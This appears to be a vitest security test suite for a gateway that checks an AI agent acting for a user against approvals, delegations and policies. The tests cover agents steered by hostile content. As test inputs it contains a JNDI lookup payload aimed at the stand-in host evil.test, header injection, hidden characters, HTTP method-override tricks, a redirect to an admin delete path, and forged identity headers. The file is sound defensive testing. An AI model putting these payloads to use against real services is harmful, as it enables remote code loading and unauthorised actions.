/**
 * Someone steers an AI agent (a trap in a page it read, a stolen program) that acts for a person. What must hold: the person decides
 * about exactly what reaches the app, and the agent never gets further than its rule, the delegation and the person's own access.
 */
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { httpRequest, wait } from '../../apps/api/src/services/agentApprovals.ts';
import { Client, createHarness, FakeConnector, type Harness } from '../helpers/harness.ts';

let h: Harness;
let fc: FakeConnector;
let admin: Client;
let alice: Client;
const got: { method: string; path: string; headers: Record<string, string>; body: string }[] = [];
let answer: { status: number; headers: Record<string, string>; body: string } = {
  status: 200,
  headers: {},
  body: '{}',
};
const APPS = ['app_wiki', 'app_grafana'];
const OLD = { ...wait };
beforeAll(async () => {
  wait.ms = 150;
  wait.everyMs = 20;
  h = await createHarness({ rateLimitPerMinute: 1_000_000, sessionRatePerMinute: 1_000_000 });
  fc = new FakeConnector(h.app, (job) => {
    got.push({
      method: job.method,
      path: job.path,
      headers: job.headers,
      body: Buffer.from(job.bodyB64 ?? '', 'base64').toString(),
    });
    return { ok: true, ...answer };
  });
  await fc.register(h.enrollmentToken);
  await fc.heartbeat();
  fc.start();
  admin = new Client(h.app);
  await admin.login('admin');
  await admin.post('/api/policies', {
    name: 'Alice may change both',
    effect: 'allow',
    priority: 1,
    subjects: { users: ['usr_alice'] },
    targets: { applications: APPS },
  });
  alice = new Client(h.app);
  await alice.login('alice');
});
afterAll(async () => {
  Object.assign(wait, OLD);
  fc.stop();
  await h.close();
});
beforeEach(async () => {
  got.length = 0;
  await h.db.query(`DELETE FROM agent_approvals`);
  answer = { status: 200, headers: { 'content-type': 'application/json' }, body: '{}' };
});

async function agent(o: { ask?: boolean; apps?: string[]; actions?: string[]; rule?: string[] } = {}) {
  const ag = (await admin.post('/api/agents', { name: `Steered ${Math.random()}`, requireDpop: false })).body;
  const p = await admin.post('/api/policies', {
    name: `Rule ${ag.id}`,
    effect: 'allow',
    subjects: { agents: [ag.id] },
    targets: { applications: o.rule ?? APPS },
  });
  expect(p.status, p.text).toBe(201);
  const d = await alice.post('/api/portal/delegations', {
    agentId: ag.id,
    applications: o.apps ?? APPS,
    actions: o.actions ?? ['read', 'write'],
    ask: o.ask ?? true,
  });
  expect(d.status, d.text).toBe(201);
  const tokenFor = async (delegation?: string) => {
    const t = await h.app.inject({
      method: 'POST',
      url: '/oauth2/token',
      payload: `grant_type=client_credentials${delegation ? `&delegation_id=${delegation}` : ''}`,
      headers: {
        'content-type': 'application/x-www-form-urlencoded',
        authorization: `Basic ${Buffer.from(`${ag.credential.clientId}:${ag.credential.clientSecret}`).toString('base64')}`,
      },
    });
    return t.json().access_token as string;
  };
  const token = await tokenFor(d.body.id);
  expect(token).toBeTruthy();
  const send = (
    method: string,
    path: string,
    x: { headers?: Record<string, string>; body?: string; host?: string; token?: string } = {},
  ) =>
    h.app.inject({
      method: method as 'POST',
      url: path,
      payload: x.body,
      headers: {
        host: `${x.host ?? 'wiki'}.apps.localhost:8080`,
        'proxy-authorization': `Bearer ${x.token ?? token}`,
        ...(x.body ? { 'content-type': 'application/json' } : {}),
        ...x.headers,
      },
    });
  const approve = async () => {
    const open = (await alice.get('/api/portal/agent-approvals')).body.items as { id: string }[];
    expect(open).toHaveLength(1);
    const r = await alice.post(`/api/portal/agent-approvals/${open[0]!.id}/approve`);
    expect(r.status, r.text).toBe(200);
  };
  return { id: ag.id as string, delegation: d.body.id as string, send, approve, tokenFor };
}

describe('what the person approves is what the app gets', () => {
  it('a header that was not shown does not reach the app, and nothing in the known ones but what belongs there', async () => {
    const a = await agent();
    const trap = '${jndi:ldap://evil.test/x}';
    const headers = {
      'user-agent': trap,
      'sec-transfer-to': 'mallory',
      'accept-transfer': 'mallory',
      via: trap,
      'x-request-id': trap,
      traceparent: trap,
      'cache-control': trap,
      accept: trap,
      'accept-language': 'en, de;q=0.5',
      'x-shown': 'yes',
    };
    const go = () => a.send('POST', '/pay', { body: '{"to":"bob"}', headers });
    expect((await go()).statusCode).toBe(428);
    await a.approve();
    expect((await go()).statusCode).toBe(200);
    expect(got).toHaveLength(1);
    expect(JSON.stringify(got[0])).not.toMatch(/jndi|mallory/);
    expect(got[0]!.headers).toMatchObject({ 'x-shown': 'yes', 'accept-language': 'en, de;q=0.5' });
    expect(got[0]!.body).toBe('{"to":"bob"}');
  });
  it('without a person to ask, headers go as they always did', async () => {
    const a = await agent({ ask: false });
    await a.send('POST', '/pay', { body: '{}', headers: { 'user-agent': 'my-agent/2.0' } });
    expect(got[0]!.headers['user-agent']).toBe('my-agent/2.0');
  });
  it.each([
    ['a header', { path: '/x', headers: { 'x-note': 'pay bob\u00ad' } }],
    ['the address', { path: '/x\u00ad', headers: {} }],
  ])('a character nobody sees in %s is refused', (_where, r) => {
    expect(httpRequest({ method: 'POST', ...r, body: undefined, tooLarge: false })).toMatchObject({ ok: false });
  });
  it('approved for the app as it is now: moved to another server meanwhile, it is asked again', async () => {
    const a = await agent();
    const go = () => a.send('POST', '/move', { body: '{}' });
    expect((await go()).statusCode).toBe(428);
    await a.approve();
    const was = (await h.db.one<{ internal_host: string }>(
      `SELECT internal_host FROM applications WHERE id = 'app_wiki'`,
    ))!;
    await h.db.query(`UPDATE applications SET internal_host = 'other.internal' WHERE id = 'app_wiki'`);
    try {
      expect((await go()).statusCode).toBe(428);
      expect(got).toHaveLength(0);
    } finally {
      await h.db.query(`UPDATE applications SET internal_host = $1 WHERE id = 'app_wiki'`, [was.internal_host]);
    }
  });
});

describe('the app sends the agent somewhere else', () => {
  it.each([301, 302, 307, 308])(
    '%i after an approved change: DNB does not follow, and the next step is asked again',
    async (status) => {
      const a = await agent();
      answer = { status, headers: { location: '/admin/delete-all' }, body: '' };
      const go = () => a.send('POST', `/step-${status}`, { body: '{"n":1}' });
      expect((await go()).statusCode).toBe(428);
      await a.approve();
      const r = await go();
      expect(r.statusCode).toBe(status);
      expect(got.map((g) => g.path)).toEqual([`/step-${status}`]);
      expect((await a.send('POST', '/admin/delete-all', { body: '{"n":1}' })).statusCode).toBe(428);
      expect(got).toHaveLength(1);
    },
  );
});

describe("a person's access lent to an agent", () => {
  it('ends at the apps they named, also when its rule and the person could open more', async () => {
    const a = await agent({ apps: ['app_wiki'], ask: false });
    expect((await a.send('GET', '/x')).statusCode).toBe(200);
    expect((await a.send('GET', '/x', { host: 'grafana' })).statusCode).toBe(403);
    expect(got).toHaveLength(1);
  });
  it('reading only stays reading, however the write is dressed up', async () => {
    const a = await agent({ actions: ['read'], ask: false });
    for (const [method, path, headers] of [
      ['POST', '/x', {}],
      ['DELETE', '/x', {}],
      ['PROPFIND', '/x', {}],
      ['GET', '/x?_method=DELETE', {}],
      ['GET', '/x', { 'x-http-method-override': 'DELETE' }],
      ['GET', '/x', { 'X-HTTP-Method': 'PUT' }],
    ] as const)
      expect((await a.send(method, path, { headers })).statusCode, `${method} ${path}`).toBeGreaterThanOrEqual(400);
    expect(got).toHaveLength(0);
  });
  it("another agent's delegation is no use to it, and without one it gets nothing in the person's name", async () => {
    const [a, b] = [await agent({ ask: false }), await agent({ ask: false })];
    expect(await b.tokenFor(a.delegation)).toBeUndefined();
    const own = await b.tokenFor();
    await b.send('GET', '/x', {
      token: own,
      headers: { 'x-dnb-user-id': 'usr_alice', 'x-dnb-user-email': 'alice@demo.dnb.local' },
    });
    for (const g of got) expect(JSON.stringify(g.headers)).not.toContain('alice');
  });
  it('the agent cannot answer for the person, nor lend itself more', async () => {
    const a = await agent();
    expect((await a.send('POST', '/x', { body: '{}' })).statusCode).toBe(428);
    const token = await a.tokenFor(a.delegation);
    const open = (await alice.get('/api/portal/agent-approvals')).body.items[0] as { id: string };
    for (const [method, url, payload] of [
      ['POST', `/api/portal/agent-approvals/${open.id}/approve`, {}],
      [
        'POST',
        '/api/portal/delegations',
        { agentId: a.id, applications: APPS, actions: ['read', 'write'], ask: false },
      ],
      ['GET', '/api/portal/agent-approvals', undefined],
    ] as const)
      for (const headers of [
        { authorization: `Bearer ${token}` },
        { cookie: `dnb_session=${token}; dnb_csrf=x`, 'x-csrf-token': 'x' },
      ])
        expect([401, 403], url).toContain((await h.app.inject({ method, url, payload, headers })).statusCode);
    expect(got).toHaveLength(0);
  });
});
